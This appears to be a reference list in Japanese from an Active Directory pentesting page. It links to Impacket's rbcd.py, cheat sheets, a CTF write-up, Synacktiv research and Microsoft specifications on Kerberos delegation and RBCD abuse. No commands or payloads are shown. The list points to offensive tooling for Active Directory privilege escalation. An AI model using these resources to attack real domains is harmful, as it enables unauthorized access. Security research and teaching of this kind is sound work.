- [6] [Impacket rbcd.py（公式）](https://github.com/fortra/impacket/blob/master/examples/rbcd.py)
- [7] [最新の構文を含むLinuxクイックチートシート](https://tldrbins.github.io/rbcd/)
- [8] [0xdf – HTB Bruno（LDAP署名無効 → KerberosリレーによるRBCD）](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [9] [Synacktiv - クロスドメインおよびクロスフォレストRBCDの調査](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd.html)
- [10] [Synacktiv - クロスドメインおよびクロスフォレストRBCDの調査：パート2](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd-part-2.html)
- [11] [Synacktiv Impacketブランチ - cross_forest_rbcd](https://github.com/synacktiv/impacket/tree/cross_forest_rbcd)
- [12] [Microsoft Learn - Kerberosの制約付き委任の概要](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [13] [Microsoft Open Specifications - クロスドメインS4U2Self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/f35b6902-6f5e-4cd0-be64-c50bbaaf54a5)
- [14] [Microsoft オープン仕様 - SamrChangePasswordUser](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-samr/9699d8ca-e1a4-433c-a8c3-d7bebeb01476)
- [15] [Microsoft Learn - KerberosでのRC4使用の検出と修復](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)
- [16] [Microsoft Open Specifications – S4U2Proxyの詳細](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/bde93b0e-f3c9-4ddf-9cd5-e9c237331c90)
- [17] [James Forshaw - 通常のユーザーアカウントを使用したRBCDの悪用](https://www.tiraniddo.dev/2022/05/exploiting-rbcd-using-normal-user.html)
- [18] [Hunter Wade - SPNのないアカウントに対するプロトコル遷移を伴わない制約付き委任の悪用](https://hunio.org/security/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts/)
- [19] [Sprocket Security - SPNのないアカウントに対するプロトコル遷移を伴わない制約付き委任の悪用](https://www.sprocketsecurity.com/blog/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts)
- [20] [Impacket PR #2324 - U2Uを使用したS4U2Proxy](https://github.com/fortra/impacket/pull/2324)
- [21] [Microsoft MS-SFU - ServicesAllowedToSendForwardedTicketsToの使用](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/6d76bf10-3c48-4e14-9992-df1bd456455e)
- [22] [Microsoft Learn - Kerberosイベントログの有効化](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/enable-kerberos-event-logging)


{{#include ../../banners/hacktricks-training.md}}
